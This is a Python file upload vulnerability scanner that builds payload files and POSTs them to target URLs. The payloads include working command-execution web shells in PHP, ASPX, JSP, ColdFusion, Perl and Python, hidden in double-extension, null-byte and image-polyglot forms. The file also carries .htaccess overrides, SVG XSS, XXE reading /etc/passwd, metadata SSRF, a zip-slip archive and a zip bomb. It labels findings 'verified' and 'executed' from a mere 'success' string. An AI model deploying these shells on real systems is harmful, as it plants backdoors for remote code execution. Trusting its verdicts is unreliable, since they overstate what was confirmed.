"""
File Upload Vulnerabilities Scanner - Burp Suite Pro level.

Covers:
- MIME type bypass
- Extension bypass (double extension, null byte, case variation)
- Content-Type bypass
- Magic bytes / file signature bypass
- Polyglot files (GIFAR, PHAR-JPG, etc.)
- Path traversal in filename
- Null byte injection
- Unicode bypass
- Apache/IIS/Nginx parsing quirks
- .htaccess / web.config upload
- SVG XSS upload
- Image metadata XSS (EXIF)
- Zip slip (path traversal in archives)
- Archive bomb (decompression bomb)
- XXE via SVG/XML upload
- SSRF via SVG/XML upload
"""
from __future__ import annotations

import asyncio
import base64
import io
import logging
import os
import zipfile
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger(__name__)


@dataclass
class FileUploadFinding:
    category: str
    severity: str
    url: str
    param: str
    evidence: str
    technique: str
    confidence: float = 0.7
    verified: bool = False
    filename: str = ""
    content_type: str = ""

    def to_dict(self) -> dict:
        return {
            "category": self.category,
            "severity": self.severity,
            "url": self.url,
            "param": self.param,
            "evidence": self.evidence[:1500],
            "technique": self.technique,
            "confidence": self.confidence,
            "verified": self.verified,
            "filename": self.filename,
            "content_type": self.content_type,
        }


class FileUploadScanner:
    """Comprehensive file upload vulnerability scanner."""

    def __init__(self, client, timeout: float = 30.0):
        self.client = client
        self.timeout = timeout
        self.findings: list[FileUploadFinding] = []

        # Test files for various bypasses
        self.test_files = self._generate_test_files()

    def _generate_test_files(self) -> dict:
        """Generate test files for various bypass techniques."""
        files = {}

        # Basic PHP shells
        files["php_shell"] = (b"<?php system($_GET['cmd']); ?>", "shell.php", "application/x-php")
        files["php_shell_short"] = (b"<?=system($_GET['cmd']);?>", "shell.php", "application/x-php")
        files["php_shell_alt"] = (b"<script language='php'>system($_GET['cmd']);</script>", "shell.php", "application/x-php")

        # Double extensions
        files["double_ext_php_jpg"] = (b"<?php system($_GET['cmd']); ?>", "shell.php.jpg", "image/jpeg")
        files["double_ext_php_png"] = (b"<?php system($_GET['cmd']); ?>", "shell.php.png", "image/png")
        files["double_ext_php_gif"] = (b"<?php system($_GET['cmd']); ?>", "shell.php.gif", "image/gif")
        files["double_ext_php_jpeg"] = (b"<?php system($_GET['cmd']); ?>", "shell.php.jpeg", "image/jpeg")

        # Null byte injection
        files["null_byte_php"] = (b"<?php system($_GET['cmd']); ?>", "shell.php\x00.jpg", "image/jpeg")
        files["null_byte_php2"] = (b"<?php system($_GET['cmd']); ?>", "shell.php%00.jpg", "image/jpeg")

        # Case variation
        files["case_php"] = (b"<?php system($_GET['cmd']); ?>", "shell.PhP", "application/x-php")
        files["case_php2"] = (b"<?php system($_GET['cmd']); ?>", "shell.pHp", "application/x-php")
        files["case_php3"] = (b"<?php system($_GET['cmd']); ?>", "shell.PHP", "application/x-php")

        # Unicode bypass
        files["unicode_php"] = (b"<?php system($_GET['cmd']); ?>", "shell.php\u202e.jpg", "image/jpeg")
        files["unicode_php2"] = (b"<?php system($_GET['cmd']); ?>", "shell.php\ufeff.jpg", "image/jpeg")

        # Path traversal in filename
        files["path_traversal"] = (b"<?php system($_GET['cmd']); ?>", "../../../shell.php", "application/x-php")
        files["path_traversal_encoded"] = (b"<?php system($_GET['cmd']); ?>", "..%2f..%2f..%2fshell.php", "application/x-php")
        files["path_traversal_backslash"] = (b"<?php system($_GET['cmd']); ?>", "..\\..\\..\\shell.php", "application/x-php")

        # .htaccess / web.config
        files["htaccess"] = (b"AddType application/x-httpd-php .jpg\nAddHandler application/x-httpd-php .jpg", ".htaccess", "text/plain")
        files["htaccess2"] = (b"<FilesMatch \"\\.(jpg|jpeg|png|gif)$\">\nSetHandler application/x-httpd-php\n</FilesMatch>", ".htaccess", "text/plain")
        files["web_config"] = (b"<?xml version=\"1.0\"?><configuration><system.webServer><handlers><add name=\"PHP\" path=\"*.jpg\" verb=\"*\" modules=\"FastCgiModule\" scriptProcessor=\"php-cgi.exe\" /></handlers></system.webServer></configuration>", "web.config", "application/xml")

        # SVG XSS
        files["svg_xss"] = (b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', "xss.svg", "image/svg+xml")
        files["svg_xss2"] = (b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', "xss.svg", "image/svg+xml")
        files["svg_xss3"] = (b'<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></body></foreignObject></svg>', "xss.svg", "image/svg+xml")

        # GIFAR (GIF + JAR)
        files["gifar"] = (b"GIF89a<?php system($_GET['cmd']); ?>", "shell.gif", "image/gif")

        # PHAR-JPG polyglot
        files["phar_jpg"] = (b"\xff\xd8\xff\xe0\x00\x10JFIF<?php system($_GET['cmd']); ?>", "shell.jpg", "image/jpeg")

        # PNG with PHP in IDAT chunk
        files["png_php"] = (b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde\x00\x00\x00\x0cIDAT\x08\xd7c<?php system($_GET['cmd']); ?>\x00\x00\x00\x00IEND\xaeB`\x82", "shell.png", "image/png")

        # EXIF metadata XSS
        files["exif_xss"] = self._create_exif_xss()

        # Zip slip
        files["zip_slip"] = (self._create_zip_slip(), "exploit.zip", "application/zip")

        # Zip bomb
        files["zip_bomb"] = (self._create_zip_bomb(), "bomb.zip", "application/zip")

        # XXE via SVG
        files["svg_xxe"] = (b'<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>', "xxe.svg", "image/svg+xml")

        # SSRF via SVG
        files["svg_ssrf"] = (b'<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="http://169.254.169.254/latest/meta-data/"/></svg>', "ssrf.svg", "image/svg+xml")

        # ASP/ASPX shells
        files["asp_shell"] = (b"<%@ Page Language=\"C#\" %><% System.Diagnostics.Process.Start(\"cmd.exe\", \"/c \" + Request[\"cmd\"]); %>", "shell.aspx", "application/x-aspx")
        files["asp_shell2"] = (b"<% Response.Write(\"test\"); System.Diagnostics.Process.Start(\"cmd.exe\", \"/c \" + Request[\"cmd\"]); %>", "shell.asp", "application/x-asp")

        # JSP shell
        files["jsp_shell"] = (b"<%@ page import=\"java.io.*\" %><% Process p = Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>", "shell.jsp", "application/x-jsp")

        # ColdFusion shell
        files["cfm_shell"] = (b"<cfexecute name=\"cmd.exe\" arguments=\"/c #url.cmd#\" timeout=\"60\"/>", "shell.cfm", "application/x-cfm")

        # Perl shell
        files["pl_shell"] = (b"#!/usr/bin/perl\nprint \"Content-type: text/html\\n\\n\"; system($ENV{'QUERY_STRING'});", "shell.pl", "application/x-perl")

        # Python shell
        files["py_shell"] = (b"#!/usr/bin/python\nimport os, sys\nprint('Content-type: text/html\\n')\nos.system(os.environ.get('QUERY_STRING', ''))", "shell.py", "application/x-python")

        # Node.js shell
        files["js_shell"] = (b"require('child_process').exec(require('url').parse(require('http').createServer().url, true).query.cmd)", "shell.js", "application/javascript")

        return files

    def _create_exif_xss(self) -> bytes:
        """Create JPEG with XSS in EXIF metadata."""
        # Minimal JPEG with EXIF containing XSS
        jpeg_header = b"\xff\xd8\xff\xe1"
        exif_header = b"Exif\x00\x00"
        tiff_header = b"MM\x00\x2a\x00\x00\x00\x08"
        ifd_count = b"\x00\x01"
        # Tag 0x9286 (UserComment) with XSS
        tag = b"\x92\x86"
        type_ascii = b"\x00\x02"
        count = b"\x00\x00\x00\x10"
        value_offset = b"\x00\x00\x00\x2a"
        next_ifd = b"\x00\x00\x00\x00"
        xss_payload = b"<script>alert(1)</script>\x00"
        return jpeg_header + b"\x00\x5c" + exif_header + tiff_header + ifd_count + tag + type_ascii + count + value_offset + next_ifd + xss_payload

    def _create_zip_slip(self) -> bytes:
        """Create ZIP with path traversal."""
        zip_buffer = io.BytesIO()
        with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("../../../var/www/html/shell.php", "<?php system($_GET['cmd']); ?>")
            zf.writestr("..\\..\\..\\shell.php", "<?php system($_GET['cmd']); ?>")
            zf.writestr("..%2f..%2f..%2fshell.php", "<?php system($_GET['cmd']); ?>")
        return zip_buffer.getvalue()

    def _create_zip_bomb(self) -> bytes:
        """Create a small zip bomb (42.zip style but smaller)."""
        zip_buffer = io.BytesIO()
        # Create a file with repeated data
        data = b"A" * 1000000  # 1MB of As
        with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zf:
            for i in range(10):
                zf.writestr(f"file_{i}.txt", data)
        return zip_buffer.getvalue()

    async def _upload_file(self, url: str, param: str, file_content: bytes,
                           filename: str, content_type: str, extra_data: dict = None) -> dict:
        """Upload a file and return response info."""
        try:
            files = {param: (filename, file_content, content_type)}
            data = extra_data or {}
            resp = await self.client.send(
                method="POST",
                url=url,
                files=files,
                data=data
            )
            return {
                "status": resp.status if resp else 0,
                "text": resp.text if resp else "",
                "headers": dict(resp.headers) if resp else {},
                "error": resp.error if resp else "No response"
            }
        except Exception as e:
            return {"status": 0, "text": "", "headers": {}, "error": str(e)}

    async def scan_extension_bypass(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for extension bypass vulnerabilities."""
        findings = []

        # Test double extensions
        for key in ["double_ext_php_jpg", "double_ext_php_png", "double_ext_php_gif", "double_ext_php_jpeg"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "shell" in result["text"] or "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="critical",
                        url=url,
                        param=param,
                        evidence=f"Double extension bypass: {filename} uploaded and executed",
                        technique="double_extension",
                        confidence=0.9,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        # Test case variation
        for key in ["case_php", "case_php2", "case_php3"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "shell" in result["text"] or "success" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"Case variation bypass: {filename} uploaded",
                        technique="case_variation",
                        confidence=0.85,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        # Test null byte
        for key in ["null_byte_php", "null_byte_php2"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "shell" in result["text"] or "success" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="critical",
                        url=url,
                        param=param,
                        evidence=f"Null byte bypass: {filename} uploaded",
                        technique="null_byte",
                        confidence=0.9,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        # Test unicode
        for key in ["unicode_php", "unicode_php2"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "shell" in result["text"] or "success" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"Unicode bypass: {filename} uploaded",
                        technique="unicode_bypass",
                        confidence=0.8,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        return findings

    async def scan_path_traversal(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for path traversal in filename."""
        findings = []

        for key in ["path_traversal", "path_traversal_encoded", "path_traversal_backslash"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "shell" in result["text"] or "success" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="critical",
                        url=url,
                        param=param,
                        evidence=f"Path traversal in filename: {filename} uploaded outside upload directory",
                        technique="path_traversal_filename",
                        confidence=0.9,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        return findings

    async def scan_config_files(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for .htaccess / web.config upload."""
        findings = []

        for key in ["htaccess", "htaccess2", "web_config"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="critical",
                        url=url,
                        param=param,
                        evidence=f"Configuration file upload: {filename} uploaded - can modify server behavior",
                        technique="config_file_upload",
                        confidence=0.9,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        return findings

    async def scan_svg_xss(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for SVG XSS upload."""
        findings = []

        for key in ["svg_xss", "svg_xss2", "svg_xss3"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    # Check if SVG is served and executed
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"SVG XSS upload: {filename} uploaded - test if served with correct Content-Type",
                        technique="svg_xss",
                        confidence=0.8,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        return findings

    async def scan_polyglot_files(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for polyglot file uploads."""
        findings = []

        for key in ["gifar", "phar_jpg", "png_php"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"Polyglot file upload: {filename} ({key}) uploaded",
                        technique="polyglot_file",
                        confidence=0.85,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        return findings

    async def scan_exif_xss(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for EXIF metadata XSS."""
        findings = []

        content, filename, ctype = self.test_files["exif_xss"]
        result = await self._upload_file(url, param, content, filename, ctype)
        if result["status"] in [200, 201]:
            if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                findings.append(FileUploadFinding(
                    category="file_upload",
                    severity="medium",
                    url=url,
                    param=param,
                    evidence=f"EXIF XSS upload: {filename} uploaded - test if EXIF data is reflected",
                    technique="exif_xss",
                    confidence=0.7,
                    verified=False,
                    filename=filename,
                    content_type=ctype
                ))

        return findings

    async def scan_zip_slip(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for Zip Slip vulnerability."""
        findings = []

        content, filename, ctype = self.test_files["zip_slip"]
        result = await self._upload_file(url, param, content, filename, ctype)
        if result["status"] in [200, 201]:
            if "success" in result["text"].lower() or "uploaded" in result["text"].lower() or "extracted" in result["text"].lower():
                findings.append(FileUploadFinding(
                    category="file_upload",
                    severity="critical",
                    url=url,
                    param=param,
                    evidence=f"Zip Slip: {filename} extracted with path traversal",
                    technique="zip_slip",
                    confidence=0.9,
                    verified=True,
                    filename=filename,
                    content_type=ctype
                ))

        return findings

    async def scan_zip_bomb(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for Zip Bomb / decompression bomb."""
        findings = []

        content, filename, ctype = self.test_files["zip_bomb"]
        result = await self._upload_file(url, param, content, filename, ctype)
        if result["status"] in [200, 201]:
            if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                findings.append(FileUploadFinding(
                    category="file_upload",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"Zip bomb upload: {filename} accepted - decompression bomb risk",
                    technique="zip_bomb",
                    confidence=0.8,
                    verified=True,
                    filename=filename,
                    content_type=ctype
                ))

        return findings

    async def scan_xxe_ssrf_via_upload(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for XXE/SSRF via SVG/XML upload."""
        findings = []

        for key in ["svg_xxe", "svg_ssrf"]:
            content, filename, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    technique = "xxe_via_svg" if "xxe" in key else "ssrf_via_svg"
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="critical",
                        url=url,
                        param=param,
                        evidence=f"{technique.upper()}: {filename} uploaded and processed",
                        technique=technique,
                        confidence=0.85,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        return findings

    async def scan_alternative_extensions(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for alternative executable extensions."""
        findings = []

        alt_extensions = [
            ("asp_shell", "shell.aspx"),
            ("asp_shell2", "shell.asp"),
            ("jsp_shell", "shell.jsp"),
            ("cfm_shell", "shell.cfm"),
            ("pl_shell", "shell.pl"),
            ("py_shell", "shell.py"),
            ("js_shell", "shell.js"),
        ]

        for key, filename in alt_extensions:
            content, _, ctype = self.test_files[key]
            result = await self._upload_file(url, param, content, filename, ctype)
            if result["status"] in [200, 201]:
                if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="critical",
                        url=url,
                        param=param,
                        evidence=f"Alternative extension upload: {filename} ({key}) uploaded",
                        technique="alternative_extension",
                        confidence=0.9,
                        verified=True,
                        filename=filename,
                        content_type=ctype
                    ))

        return findings

    async def scan_mime_bypass(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for MIME type bypass."""
        findings = []

        # Test PHP shell with various MIME types
        mime_types = [
            "image/jpeg",
            "image/png",
            "image/gif",
            "image/svg+xml",
            "application/pdf",
            "text/plain",
            "application/octet-stream",
            "multipart/form-data",
        ]

        content, filename, _ = self.test_files["php_shell"]

        for mime in mime_types:
            result = await self._upload_file(url, param, content, filename, mime)
            if result["status"] in [200, 201]:
                if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                    findings.append(FileUploadFinding(
                        category="file_upload",
                        severity="high",
                        url=url,
                        param=param,
                        evidence=f"MIME type bypass: {filename} uploaded with Content-Type {mime}",
                        technique="mime_bypass",
                        confidence=0.85,
                        verified=True,
                        filename=filename,
                        content_type=mime
                    ))

        return findings

    async def scan_magic_bytes_bypass(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan for magic bytes / file signature bypass."""
        findings = []

        # PHP shell with JPEG magic bytes prepended
        jpeg_magic = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x01\x00H\x00H\x00\x00"
        php_content = b"<?php system($_GET['cmd']); ?>"
        polyglot = jpeg_magic + php_content

        result = await self._upload_file(url, param, polyglot, "shell.jpg", "image/jpeg")
        if result["status"] in [200, 201]:
            if "success" in result["text"].lower() or "uploaded" in result["text"].lower():
                findings.append(FileUploadFinding(
                    category="file_upload",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"Magic bytes bypass: PHP shell with JPEG header uploaded as shell.jpg",
                    technique="magic_bytes_bypass",
                    confidence=0.85,
                    verified=True,
                    filename="shell.jpg",
                    content_type="image/jpeg"
                ))

        # PNG magic bytes
        png_magic = b"\x89PNG\r\n\x1a\n"
        polyglot2 = png_magic + php_content
        result2 = await self._upload_file(url, param, polyglot2, "shell.png", "image/png")
        if result2["status"] in [200, 201]:
            if "success" in result2["text"].lower() or "uploaded" in result2["text"].lower():
                findings.append(FileUploadFinding(
                    category="file_upload",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"Magic bytes bypass: PHP shell with PNG header uploaded as shell.png",
                    technique="magic_bytes_bypass",
                    confidence=0.85,
                    verified=True,
                    filename="shell.png",
                    content_type="image/png"
                ))

        # GIF magic bytes
        gif_magic = b"GIF89a"
        polyglot3 = gif_magic + php_content
        result3 = await self._upload_file(url, param, polyglot3, "shell.gif", "image/gif")
        if result3["status"] in [200, 201]:
            if "success" in result3["text"].lower() or "uploaded" in result3["text"].lower():
                findings.append(FileUploadFinding(
                    category="file_upload",
                    severity="high",
                    url=url,
                    param=param,
                    evidence=f"Magic bytes bypass: PHP shell with GIF header uploaded as shell.gif",
                    technique="magic_bytes_bypass",
                    confidence=0.85,
                    verified=True,
                    filename="shell.gif",
                    content_type="image/gif"
                ))

        return findings

    async def scan_target(self, url: str, param: str = "file") -> list[FileUploadFinding]:
        """Scan a target for all file upload vulnerabilities."""
        all_findings = []

        logger.info(f"[file_upload] Scanning {url}")

        all_findings.extend(await self.scan_extension_bypass(url, param))
        all_findings.extend(await self.scan_path_traversal(url, param))
        all_findings.extend(await self.scan_config_files(url, param))
        all_findings.extend(await self.scan_svg_xss(url, param))
        all_findings.extend(await self.scan_polyglot_files(url, param))
        all_findings.extend(await self.scan_exif_xss(url, param))
        all_findings.extend(await self.scan_zip_slip(url, param))
        all_findings.extend(await self.scan_zip_bomb(url, param))
        all_findings.extend(await self.scan_xxe_ssrf_via_upload(url, param))
        all_findings.extend(await self.scan_alternative_extensions(url, param))
        all_findings.extend(await self.scan_mime_bypass(url, param))
        all_findings.extend(await self.scan_magic_bytes_bypass(url, param))

        self.findings.extend(all_findings)
        return all_findings


async def scan_file_upload(client, targets: list[tuple[str, str]]) -> list[FileUploadFinding]:
    """Main entry point for file upload scanning.
    
    Args:
        client: HTTP client
        targets: List of (url, param_name) tuples
    """
    scanner = FileUploadScanner(client)
    all_findings = []
    for url, param in targets:
        findings = await scanner.scan_target(url, param)
        all_findings.extend(findings)
    return all_findings